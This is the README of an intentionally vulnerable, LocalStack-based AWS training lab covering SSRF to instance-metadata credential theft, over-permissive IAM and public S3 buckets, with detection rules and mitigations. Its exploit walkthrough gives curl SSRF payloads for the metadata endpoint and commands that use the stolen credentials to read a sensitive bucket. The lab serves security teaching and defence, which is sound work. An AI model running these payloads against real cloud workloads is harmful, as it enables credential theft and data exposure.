# vuln-aws-lab

[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](LICENSE)
[![Terraform](https://img.shields.io/badge/IaC-Terraform-844FBA)](terraform/)
[![AWS](https://img.shields.io/badge/cloud-AWS%20(LocalStack)-FF9900)](docker-compose.yml)

A small, **intentionally vulnerable** AWS-style lab you can run locally (LocalStack + Docker) to practice:

- **SSRF → IMDS credential theft** (cloud metadata endpoint abuse)
- **Over-permissive IAM** (wildcard S3/IAM actions on a workload role)
- **Public S3 bucket misconfiguration** (public ACL/policy)

Includes Terraform (LocalStack-compatible), a vulnerable demo app, an exploit walkthrough, and **detections** (CloudTrail/Sigma) + mitigations.

> **Safety / legal:** For authorized learning only. Deploy **only** in your own isolated AWS account or LocalStack. Do not point the techniques at systems you do not own. Tear everything down when done.

## Architecture

```
[attacker] -> GET /fetch?url=... -> [vuln-app container]
                                         |
                                         | SSRF to http://169.254.169.254/
                                         v
                                   [IMDS / metadata]
                                         |
                                         v
                              [instance role creds]  (over-permissive IAM)
                                         |
                                         v
                                   [S3: list/get/put on sensitive bucket]
```

Terraform provisions (against LocalStack by default): a “sensitive” S3 bucket, a public-misconfigured bucket, and an over-permissive IAM role/policy.

## Quick start (LocalStack)

Prereqs: Docker, docker-compose, terraform.

```bash
git clone https://github.com/astrakp/vuln-aws-lab.git
cd vuln-aws-lab

# 1) Start LocalStack + the vulnerable app
docker compose up -d

# 2) Provision the vulnerable cloud resources (targets LocalStack)
cd terraform
terraform init
terraform apply -auto-approve
cd ..
```

The vulnerable app runs at `http://127.0.0.1:5000`.

## The vulnerabilities (intentional)

| # | Component | Misconfiguration | Impact |
|---|---|---|---|
| 1 | `app/` | Fetches user-supplied URL with no allowlist | SSRF (reach internal/metadata endpoints) |
| 2 | IAM policy | `s3:*`, `iam:Get*`/`List*` on `*` | Stolen creds can read/write buckets |
| 3 | S3 bucket | Public-read ACL / permissive policy | Data exposure without creds (misconfig) |

## Exploit walkthrough (lab only)

### 1) SSRF against the app
```bash
# Normal use
curl 'http://127.0.0.1:5000/fetch?url=http://example.com'

# SSRF to the metadata endpoint (simulated in lab via /latest/meta-data route)
curl 'http://127.0.0.1:5000/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/'
curl 'http://127.0.0.1:5000/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/demo-role'
```
This returns temporary credentials (in LocalStack they’re simulated) — the same primitive that compromises real workloads when IMDSv1 is exposed.

### 2) Abuse over-permissive IAM creds
```bash
# configure a profile with the stolen creds (example)
export AWS_ACCESS_KEY_ID=<AccessKeyId>
export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
export AWS_SESSION_TOKEN=<Token>
export AWS_ENDPOINT_URL=http://localhost:4566

aws --endpoint-url=$AWS_ENDPOINT_URL s3 ls
aws --endpoint-url=$AWS_ENDPOINT_URL s3 cp s3://vulnlab-sensitive-data/secret.txt -
```

### 3) Public bucket exposure
```bash
# Public bucket is readable without auth (misconfigured ACL/policy)
aws --endpoint-url=http://localhost:4566 s3 ls s3://vulnlab-public-assets --no-sign-request
```

Full walkthrough: [`docs/walkthrough.md`](docs/walkthrough.md). Mitigations: [`docs/mitigation.md`](docs/mitigation.md).

## Detections

Defensive rules mapped to the lab behaviors (see `detections/`):

- `detections/sigma_ssrf_metadata.yml` — web logs showing requests to `169.254.169.254` / metadata paths (SSRF indicator).
- `detections/cloudtrail_s3_public_acl.yml` — CloudTrail `PutBucketAcl`/`PutBucketPolicy` making a bucket public.
- `detections/cloudtrail_imds_cred_exfil.yml` — CloudTrail anomalies: S3 access from unexpected principal/source after metadata-role use (hunting query).

These are starter rules — tune to your environment before production use.

## Repo layout

```
app/            vulnerable SSRF demo service (Flask)
terraform/      LocalStack-compatible AWS resources (IAM + S3 misconfigs)
detections/     Sigma / CloudTrail detection rules
docs/           walkthrough + mitigations
docker-compose.yml
```

## Teardown

```bash
cd terraform && terraform destroy -auto-approve && cd ..
docker compose down -v
```

## Notes

- IMDS in this lab is **simulated** by the demo app for safe local practice; on real EC2 the same SSRF reaches the real `169.254.169.254` IMDSv1 endpoint unless IMDSv2 is enforced.
- The Terraform config defaults to LocalStack endpoints; to target a real (isolated, owned) account, remove the endpoint overrides in `terraform/provider.tf` and review costs/permissions.

## License

MIT
